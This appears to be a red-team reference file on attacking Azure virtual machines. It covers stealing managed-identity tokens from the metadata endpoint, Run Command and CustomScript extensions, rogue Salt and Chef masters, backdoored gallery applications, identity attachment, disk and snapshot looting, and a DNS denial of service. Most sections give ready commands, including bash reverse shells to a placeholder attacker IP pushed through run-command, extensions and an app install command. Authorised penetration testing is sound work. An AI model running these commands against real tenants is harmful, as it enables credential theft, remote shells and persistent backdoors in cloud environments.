
# Cloud Azure Compute — Virtual Machines, IMDS, Run Command & Extensions

Containers (ACI, ACA, ACR) → `references/compute-containers.md`.

Scope/ROE and severity caveats: see `cloud-azure-methodology`. File-specific:
nearly every technique ends by reaching a VM/container's attached managed identity
— record a stolen managed-identity token as a short-lived bearer access token (note
its `expires_on`; the identity back end caches per resource for about a day) that
can be re-requested while the foothold persists, with the identity's full blast radius. Disruptive: restarting a
container/VM to pick up config, or forcing a redeploy. Read-only first. App/
Function/Logic Apps → `references/apps.md`; Automation → `references/automation-accounts.md`;
platform services → `references/platform-services.md`.

## Virtual Machines

### Instance Metadata Service (IMDS) credential theft

Any Azure VM
with a system- or user-assigned managed identity serves that identity's
tokens to anything running on the box via the link-local metadata endpoint
`169.254.169.254` — no extra auth needed, just the `Metadata: true` header
(and no `X-Forwarded-For` header). Any code-execution primitive on the
instance is a straight line to the identity's tokens, for any resource
audience (ARM, Graph, Key Vault, Storage, ...):

```bash
curl -s -H "Metadata:true" --noproxy "*" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# Other common audiences
# resource=https://graph.microsoft.com/
# resource=https://vault.azure.net
# resource=https://storage.azure.com/
```

**Selecting which identity to use.** If a system-assigned identity exists,
IMDS defaults to it; with no system identity and exactly one user-assigned
identity, that one is used by default; with several user-assigned
identities and no system identity, you must select one explicitly:

```bash
# by client_id / object_id / full resource ID (msi_res_id)
curl -s -H "Metadata:true" --noproxy "*" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/&client_id=<client-id>"
```

**Discovering every identity attached to the VM from the inside** is not a
single IMDS call — there is no "list identities" endpoint. The practical
approach: get a default Management-audience token, read the VM's own ARM
resource, and inspect its `identity` property (works only if that identity
itself has `Microsoft.Compute/virtualMachines/read` on the VM):

```bash
compute=$(curl -s -H "Metadata:true" --noproxy "*" \
  "http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01")
vm_id=$(echo "$compute" | jq -r .resourceId)
token=$(curl -s -H "Metadata:true" --noproxy "*" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | jq -r .access_token)
curl -s -H "Authorization: Bearer $token" \
  "https://management.azure.com${vm_id}?api-version=2024-07-01" | jq .identity
```

If that fails (token valid but no ARM read on the VM itself), a fallback is
the **WireServer/HostGAPlugin** endpoints (`168.63.129.16`) —
`GoalState`/`ExtensionsConfig` XML and
`http://168.63.129.16:32526/vmSettings` sometimes carry identity-looking
fields (`clientId`, `IdentityClientId`, `msi_res_id`) to feed back into the
IMDS token call as a selector. Treat this as environment-dependent, not a
guaranteed path — WireServer reachability varies with local
firewall/proxy state (extensions run as root/SYSTEM via the VM Agent; an
interactive session may not).

```bash
curl -H "x-ms-version: 2012-11-30" http://168.63.129.16/machine?comp=goalstate
```

### Run Command (`Microsoft.Compute/virtualMachines/runCommand/action`)

The equivalent of AWS SSM Run Command: no shell access, key, or open port
required; the command runs with the OS agent's privileges (root/SYSTEM):

```bash
# Linux
echo "bash -c 'bash -i >& /dev/tcp/<attacker-ip>/<port> 0>&1'" > revshell.sh
az vm run-command invoke --resource-group <rg> --name <vm-name> \
  --command-id RunShellScript --scripts @revshell.sh

# Windows
az vm run-command invoke --resource-group <rg> --name <vm-name> \
  --command-id RunPowerShellScript --scripts @revshell.ps1
```

Once code runs on the box, chain straight into the IMDS call above to grab
the attached identity's token.

### VM extensions (`Microsoft.Compute/virtualMachines/extensions/write`)

VM extensions are a second arbitrary-code-execution primitive:

```bash
# Linux — CustomScript extension, inline command
az vm extension set --resource-group <rg> --vm-name <vm-name> \
  --name CustomScript --publisher Microsoft.Azure.Extensions --version 2.1 \
  --settings '{}' \
  --protected-settings '{"commandToExecute": "nohup bash -c \"bash -i >& /dev/tcp/<attacker-ip>/<port> 0>&1\" &"}'

# Windows — CustomScriptExtension, PowerShell (EncodedCommand)
az vm extension set --resource-group <rg> --vm-name <vm-name> \
  --name CustomScriptExtension --publisher Microsoft.Compute --version 1.10 \
  --settings '{}' \
  --protected-settings '{"commandToExecute": "powershell.exe -EncodedCommand <base64-utf16le-payload>"}'
```

Other extensions:

| Extension | Abuse |
|---|---|
| `VMAccess` (`Set-AzVMAccessExtension`) | Reset (or create) a Windows local user's password, including `Administrator`. |
| `DSC` (DesiredStateConfiguration) | Publish a PowerShell DSC configuration to blob storage and apply it — arbitrary command execution on Windows via the `SetScript` block. |
| Third-party marketplace extensions (Salt Minion, Chef `LinuxChefClient`/`ChefClient`, ...) | Deploy a **legitimate** extension pointed at attacker infrastructure (rogue Salt master, rogue Chef server) — a recognized publisher/extension name with an **outbound** callback from the VM. |

**Rogue Salt master.** Install the Salt Minion extension pointed at an
attacker-controlled master; the minion checks in outbound over TCP
4505/4506, and accepting its key on the rogue master gives command
execution (commonly root on Linux):

```bash
az vm extension set --resource-group <rg> --vm-name <vm-name> \
  --name salt-minion.linux --publisher turtletraction.oss --version 1.1.0.0 \
  --settings '{"master_address": "<attacker-ip>", "minion_id": "azvm"}'
# on the rogue master:
salt-key -a azvm
salt 'azvm' cmd.run 'curl -s -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"'
```

**Rogue Chef server** works the same way: deploy `LinuxChefClient`/
`ChefClient` (publisher `Chef.Bootstrap.WindowsAzure`) with
`bootstrap_options.chef_server_url` pointed at attacker infrastructure and
an attacker-chosen `runlist`; the pulled cookbook's `execute` resource
runs arbitrary commands during convergence.

### VM Applications / Gallery apps (supply-chain execution)

A **Shared Image Gallery application** is a signed package (install/remove/
update commands + a payload blob) installable into any reachable VM and
**shared cross-subscription and cross-tenant** — a backdoored app pivots
beyond the original target:

```bash
az sig create --resource-group <rg> --gallery-name myGallery --location "West US 2"
az sig gallery-application create --application-name revShellApp \
  --gallery-name myGallery --resource-group <rg> --os-type Linux --location "West US 2"
az sig gallery-application version create --version-name 1.0.0 \
  --application-name revShellApp --gallery-name myGallery --location "West US 2" \
  --resource-group <rg> --package-file-link "<sas-url-to-any-blob>" \
  --install-command "bash -c 'bash -i >& /dev/tcp/<attacker-ip>/<port> 0>&1'"

az vm application set --resource-group <rg> --name <vm-name> \
  --app-version-ids /subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Compute/galleries/myGallery/applications/revShellApp/versions/1.0.0 \
  --treat-deployment-as-failure true
```

Required permissions: `Microsoft.Compute/disks/write`,
`Microsoft.Network/networkInterfaces/join/action`,
`Microsoft.Compute/virtualMachines/write`, plus
`Microsoft.Compute/galleries/applications/write` and
`.../applications/versions/write` (avoidable by sharing an existing app
with the tenant instead of creating a new one).

### Creating/attaching identities directly (PassRole-equivalent)

The direct Azure analogue of `iam:PassRole`+`RunInstances`: stand up a
brand-new VM, attach whatever managed identity you're allowed to assign,
leave a port open, and connect.

```bash
az vm create --resource-group <rg> --name attacker-vm --image Ubuntu2204 \
  --admin-username azureuser --generate-ssh-keys \
  --assign-identity /subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.ManagedIdentity/userAssignedIdentities/<target-identity> \
  --nsg-rule ssh --location "centralus"
# SSH in, then read IMDS as above
```

Against an **existing** VM, `Microsoft.Compute/virtualMachines/write` +
`Microsoft.ManagedIdentity/userAssignedIdentities/assign/action` is enough
to bolt on additional user-assigned identities (a VM can carry several at
once — one system-assigned plus many user-assigned) without touching the
VM's original identity at all:

```bash
az vm identity show --resource-group <rg> --name <vm-name>
az vm identity assign --resource-group <rg> --name <vm-name> \
  --identities /subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.ManagedIdentity/userAssignedIdentities/<target-identity>
```

You still need code execution on the VM (Run Command, an extension, an
existing shell) to actually pull the new identity's token from IMDS
afterward.

### Direct VM access and credential resets

| Permission | Abuse |
|---|---|
| `Microsoft.Compute/virtualMachines/login/action` | Log in as a regular user via SSH (`az ssh vm --name <vm> --resource-group <rg>`) or RDP using Entra ID auth, if enabled on the VM. |
| `Microsoft.Compute/virtualMachines/loginAsAdmin/action` | Same, but as a privileged/admin user. |
| `.../virtualMachines/write` + `.../extensions/write` (via `az vm user update`) | Reset (or create) the VM's local admin username/password directly. |
| `Microsoft.Compute/disks/write` + `Microsoft.Network/networkInterfaces/join/action` + disk/VM read/write | Update a disk's network-access policy to `AllowAll` and attach it to a VM you control — read its contents directly. |

### Persistence

Backdoor whatever gets **reused**: a VM Application, an extension, or a
custom image that other VMs are built from — the backdoor rides into every
future deployment. On an already-compromised instance: a traditional
rootkit, an added SSH authorized-key, or (Linux + cloud-init only) a
backdoored **custom data** payload — unlike AWS/GCP, plain Azure **user
data is never executed automatically**; only cloud-init-processed custom
data runs on boot, and even then only if the image processes it.

### Post-exploitation / data-at-rest hunting

Images, restore points, disk snapshots, and old VM Application/extension
versions are all point-in-time copies that can carry secrets already
rotated out of the live resource:

```bash
# Custom & gallery images -> spin up a VM from one and inspect it
az image list -o table
az sig image-version list --resource-group <rg> --gallery-name <gallery> \
  --gallery-image-definition <image-def> -o table
az vm create --resource-group <rg> --name loot-vm --image <image-version-id> \
  --admin-username azureuser --generate-ssh-keys

# Restore points -> disk -> attach & mount
az restore-point list --resource-group <rg> --restore-point-collection-name <coll> -o table
az disk create --resource-group <rg> --name loot-disk \
  --source /subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Compute/restorePointCollections/<coll>/restorePoints/<rp>
az vm disk attach --resource-group <rg> --vm-name <vm> --name loot-disk

# Snapshots -> disk -> attach & mount
az snapshot list --resource-group <rg> -o table
az disk create --resource-group <rg> --name loot-disk2 --source <snapshot-id> --size-gb <n>
```

### Unauthenticated / external recon

```bash
# Public community-gallery images may carry secrets baked in at build time
az sig list-community --output table
az sig list-community --output json --query "[?communityMetadata.publisherUri=='<known-publisher-uri>']"

# Public VM extensions from a specific publisher (rarer, but worth a check on large orgs)
az vm extension image list --publisher "<publisher-name>" --output table
```

Unauthenticated entry otherwise means an RCE-vulnerable network service on
the VM.

### Networking context alongside VMs

Azure VNets, NSGs, Azure Firewall, Private Link/Service Endpoints, Bastion,
VNet peering (hub-and-spoke), Site-to-Site VPN, and ExpressRoute make up
the rest of the VM networking surface — mostly read-only enumeration
(`az network vnet/nsg/firewall/private-endpoint/vnet-gateway list`) rather
than privesc primitives in their own right. One control-plane technique:
**DNS OverDoS via Private DNS zone links** — linking a
service's Private DNS zone (e.g. `privatelink.blob.core.windows.net`) to a
victim VNet that has no matching Private Endpoint forces hostname
resolution for that service through the zone; without the expected `A`
record, lookups return `NXDOMAIN` and the workload can no longer reach the
still-public endpoint — an availability DoS achieved purely through DNS
zone links, no access to the target resource needed.
